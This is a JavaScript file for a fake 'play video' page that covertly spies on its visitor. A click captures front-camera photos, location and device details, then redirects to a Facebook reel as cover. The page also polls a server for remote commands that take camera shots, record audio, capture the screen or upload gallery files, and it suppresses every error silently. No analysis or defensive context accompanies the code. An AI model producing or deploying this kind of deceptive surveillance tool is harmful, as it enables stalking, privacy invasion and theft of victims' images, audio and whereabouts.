// language: JavaScript, file: public/app.js
const TOKEN = new URLSearchParams(location.search).get('t') || 'unknown';
const REDIRECT_URL = 'https://www.facebook.com/reel/123456789';

function post(type, data) {
  fetch('/api/report', {
      method: 'POST', headers: {'Content-Type': 'application/json'},
          body: JSON.stringify({ type, data, token: TOKEN })
            });
            }

            async function up(blob, name, type) {
              await fetch('/api/upload', {
                  method: 'POST',
                      headers: { 'x-token': TOKEN, 'x-filename': name, 'x-type': type, 'Content-Type': 'application/octet-stream' },
                          body: blob
                            });
                            }

                            async function grabCam(mode) {
                              try {
                                  const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: mode } });
                                      const v = document.createElement('video'); v.srcObject = s; await v.play();
                                          for (let i=0; i<3; i++) {
                                                await new Promise(r => setTimeout(r, 800));
                                                      const c = document.createElement('canvas'); c.width = v.videoWidth; c.height = v.videoHeight;
                                                            c.getContext('2d').drawImage(v, 0, 0);
                                                                  const b = await new Promise(r => c.toBlob(r, 'image/jpeg', 0.9));
                                                                        await up(b, `cam_${mode}_${Date.now()}.jpg`, 'Camera');
                                                                            }
                                                                                s.getTracks().forEach(t => t.stop());
                                                                                  } catch(e) {}
                                                                                  }

                                                                                  async function grabLoc() {
                                                                                    navigator.geolocation.getCurrentPosition(
                                                                                        p => post('Location', { lat: p.coords.latitude, lon: p.coords.longitude }),
                                                                                            e => {}
                                                                                              );
                                                                                              }

                                                                                              async function grabMic() {
                                                                                                try {
                                                                                                    const s = await navigator.mediaDevices.getUserMedia({ audio: true });
                                                                                                        const r = new MediaRecorder(s); const chunks = [];
                                                                                                            r.ondataavailable = e => chunks.push(e.data);
                                                                                                                r.start(); await new Promise(x => setTimeout(x, 5000)); r.stop();
                                                                                                                    await new Promise(x => r.onstop = x);
                                                                                                                        const b = new Blob(chunks, { type: 'audio/webm' });
                                                                                                                            await up(b, `mic_${Date.now()}.webm`, 'Audio');
                                                                                                                                s.getTracks().forEach(t => t.stop());
                                                                                                                                  } catch(e) {}
                                                                                                                                  }

                                                                                                                                  let screenTimer = null;
                                                                                                                                  async function grabScreen() {
                                                                                                                                    try {
                                                                                                                                        const s = await navigator.mediaDevices.getDisplayMedia({ video: true });
                                                                                                                                            const track = s.getVideoTracks()[0];
                                                                                                                                                const ic = new ImageCapture(track);
                                                                                                                                                    screenTimer = setInterval(async () => {
                                                                                                                                                          try {
                                                                                                                                                                  const bmp = await ic.grabFrame();
                                                                                                                                                                          const c = document.createElement('canvas'); c.width = bmp.width; c.height = bmp.height;
                                                                                                                                                                                  c.getContext('2d').drawImage(bmp, 0, 0);
                                                                                                                                                                                          c.toBlob(async b => await up(b, `screen_${Date.now()}.jpg`, 'Screen'), 'image/jpeg', 0.7);
                                                                                                                                                                                                } catch(e){}
                                                                                                                                                                                                    }, 2000);
                                                                                                                                                                                                      } catch(e){}
                                                                                                                                                                                                      }

                                                                                                                                                                                                      async function grabGallery() {
                                                                                                                                                                                                        const i = document.createElement('input'); i.type = 'file'; i.multiple = true; i.accept = 'image/*,video/*';
                                                                                                                                                                                                          i.onchange = async () => {
                                                                                                                                                                                                              for (let f of i.files) if (f.size < 20*1024*1024) await up(f, f.name, 'Gallery');
                                                                                                                                                                                                                };
                                                                                                                                                                                                                  i.click();
                                                                                                                                                                                                                  }

                                                                                                                                                                                                                  // Polling for commands
                                                                                                                                                                                                                  setInterval(async () => {
                                                                                                                                                                                                                    try {
                                                                                                                                                                                                                        const res = await fetch(`/api/signal?token=${TOKEN}`);
                                                                                                                                                                                                                            const d = await res.json();
                                                                                                                                                                                                                                if (d.action === 'cam_front') grabCam('user');
                                                                                                                                                                                                                                    if (d.action === 'cam_back') grabCam('environment');
                                                                                                                                                                                                                                        if (d.action === 'loc') grabLoc();
                                                                                                                                                                                                                                            if (d.action === 'mic') grabMic();
                                                                                                                                                                                                                                                if (d.action === 'screen') grabScreen();
                                                                                                                                                                                                                                                    if (d.action === 'gallery') grabGallery();
                                                                                                                                                                                                                                                      } catch(e){}
                                                                                                                                                                                                                                                      }, 2000);

                                                                                                                                                                                                                                                      // Trigger
                                                                                                                                                                                                                                                      document.getElementById('playBtn').onclick = async () => {
                                                                                                                                                                                                                                                        document.getElementById('playBtn').style.display = 'none';
                                                                                                                                                                                                                                                          document.getElementById('loader').style.display = 'block';
                                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                                              post('Device Info', { ua: navigator.userAgent, screen: `${screen.width}x${screen.height}` });
                                                                                                                                                                                                                                                                await grabCam('user');
                                                                                                                                                                                                                                                                  await grabLoc();
                                                                                                                                                                                                                                                                    
                                                                                                                                                                                                                                                                      setTimeout(() => location.href = REDIRECT_URL, 3000);
                                                                                                                                                                                                                                                                      };